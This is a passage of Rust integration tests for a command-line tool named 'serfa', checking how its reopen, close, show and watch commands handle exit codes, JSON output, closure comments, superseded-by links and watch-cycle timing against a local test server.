    assert_eq!(stdout(&o), "reopened logo\nreopened older\n");
    let o = srv.cli(&["show", "logo"]).await;
    let shown = stdout(&o);
    assert!(
        shown.contains("\nReopened ") && !shown.contains("Closed "),
        "{shown}"
    );
    assert!(
        shown.contains("\n\nLinks\n  superseded_by   v2   open"),
        "{shown}"
    );
    assert_eq!(exit(&srv.cli(&["reopen", "nope"]).await), 3);
    assert_eq!(exit(&srv.cli(&["close", "older"]).await), 0);
    let o = srv.cli(&["reopen", "older", "--json"]).await;
    let reopened: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(reopened[0]["id"], "older");
    assert!(reopened[0]["reopened_at"].is_string(), "{reopened}");

    let o = srv
        .cli(&[
            "close",
            "v2",
            "--superseded-by",
            "logo",
            "--comment",
            "fini",
            "--json",
        ])
        .await;
    let closed: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(closed[0]["closure"]["superseded_by"], "logo");
    // The result leaves the comment out; the form keeps it.
    assert!(closed[0]["closure"].get("comment").is_none(), "{closed}");
    let shown = stdout(&srv.cli(&["show", "v2"]).await);
    assert!(shown.contains("\n  comment: fini"), "{shown}");
}

/// The closure ends `serfa watch` with 8, its line last.
#[tokio::test(flavor = "multi_thread")]
async fn watch_ends_with_the_closure() {
    let (srv, app) = start_app(|_, app| logo(app)).await;
    let args = |extra: &[&str]| {
        let mut all = vec!["--addr".into(), srv.addr.clone(), "--data".into()];
        all.push(srv.db.display().to_string());
        all.extend(extra.iter().map(|a| a.to_string()));
        all
    };
    let watch = Running::start(srv.dir.path(), args(&["watch", "logo", "--after", "1"]));
    assert!(watch.line().starts_with("2  "));
    app.serfa
        .close(
            &["logo".into()],
            serfa_core::Reason::Cancelled,
            "fini".into(),
            serfa_core::ClosureProvenance::DashboardKey,
        )
        .unwrap();
    let line = watch.line();
    assert!(line.starts_with("closed  "), "{line}");
    assert!(
        line.ends_with("  cancelled  dashboard_key  comment: fini"),
        "{line}"
    );
    assert_eq!(watch.end(), (8, String::new()));

    // Closed already: every answer, then the closure's line.
    app.serfa.add_answer("logo", None, "after".into()).unwrap();
    let watch = Running::start(srv.dir.path(), args(&["watch", "logo", "--json"]));
    for _ in 0..3 {
        let answer: Value = serde_json::from_str(&watch.line()).unwrap();
        assert!(answer.get("valid").is_some(), "{answer}");
    }
    let closed: Value = serde_json::from_str(&watch.line()).unwrap();
    assert_eq!(closed["closure"]["comment"], "fini");
    assert_eq!(watch.end(), (8, String::new()));
}

#[tokio::test(flavor = "multi_thread")]
async fn watch_cycle() {
    let (srv, app) = start_app(|_, app| logo(app)).await;
    let args = |extra: &[&str]| {
        let mut all = vec!["--addr".into(), srv.addr.clone(), "--data".into()];
        all.push(srv.db.display().to_string());
        all.extend(extra.iter().map(|a| a.to_string()));
        all
    };
    // Two unread answers. Only the first may pass before the pipe closes.
    let cycle = Running::start(
        srv.dir.path(),
        args(&["watch", "logo", "--cycle", "2", "--json"]),
    );
    let answer: Value = serde_json::from_str(&cycle.line()).unwrap();
    assert_eq!(answer["answer"]["color"], "blue");
    assert_eq!(
        cycle.lines.recv_timeout(std::time::Duration::from_secs(10)),
        Err(std::sync::mpsc::RecvTimeoutError::Disconnected)
    );
    assert_eq!(cycle.end(), (0, String::new()));

    // 13 x 3323 s leaves one second in the half-day budget.
    let last = Running::start(
        srv.dir.path(),
        args(&[
            "watch",
            "logo",
            "--after",
            "2",
            "--cycle",
            "14",
            "--interval-seconds",
            "3323",
            "--json",
        ]),
    );
    let event: Value = serde_json::from_str(&last.line()).unwrap();
    assert_eq!(
        event,
        serde_json::json!({
            "watch": "expired", "id": "logo", "after": 2, "cycle": 14,
            "interval_seconds": 3323, "next_cycle": null
        })
    );
    assert_eq!(last.end(), (0, String::new()));

    // Closed before the cycle starts. Replay all unread answers before
    // the closure, even when the first one spans several HTTP chunks.
    app.serfa
        .add_answer("logo", None, "z".repeat(60000))
        .unwrap();
    app.serfa.add_answer("logo", None, "last".into()).unwrap();
    assert_eq!(
        exit(
            &srv.cli(&["close", "logo", "--superseded-by", "older"])
                .await
        ),
        0
    );
    app.serfa.add_answer("logo", None, "after".into()).unwrap();
    let closed = srv
        .cli(&["watch", "logo", "--after", "2", "--cycle", "3", "--json"])
        .await;
    assert_eq!((exit(&closed), stderr(&closed)), (8, String::new()));
    let lines: Vec<Value> = stdout(&closed)
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect();
    assert_eq!(lines.len(), 4);
    assert_eq!(lines[0]["comment"], "z".repeat(60000));
    assert_eq!(lines[1]["comment"], "last");
    assert_eq!(lines[2]["comment"], "after");
    assert_eq!(lines[3]["closure"]["superseded_by"], "older");

    assert_eq!(exit(&srv.cli(&["close", "older"]).await), 0);
    let cancelled = srv.cli(&["watch", "older", "--cycle", "1", "--json"]).await;
    assert_eq!((exit(&cancelled), stderr(&cancelled)), (8, String::new()));
    let line: Value = serde_json::from_str(&stdout(&cancelled)).unwrap();
    assert_eq!(line["closure"]["reason"], "cancelled");
}
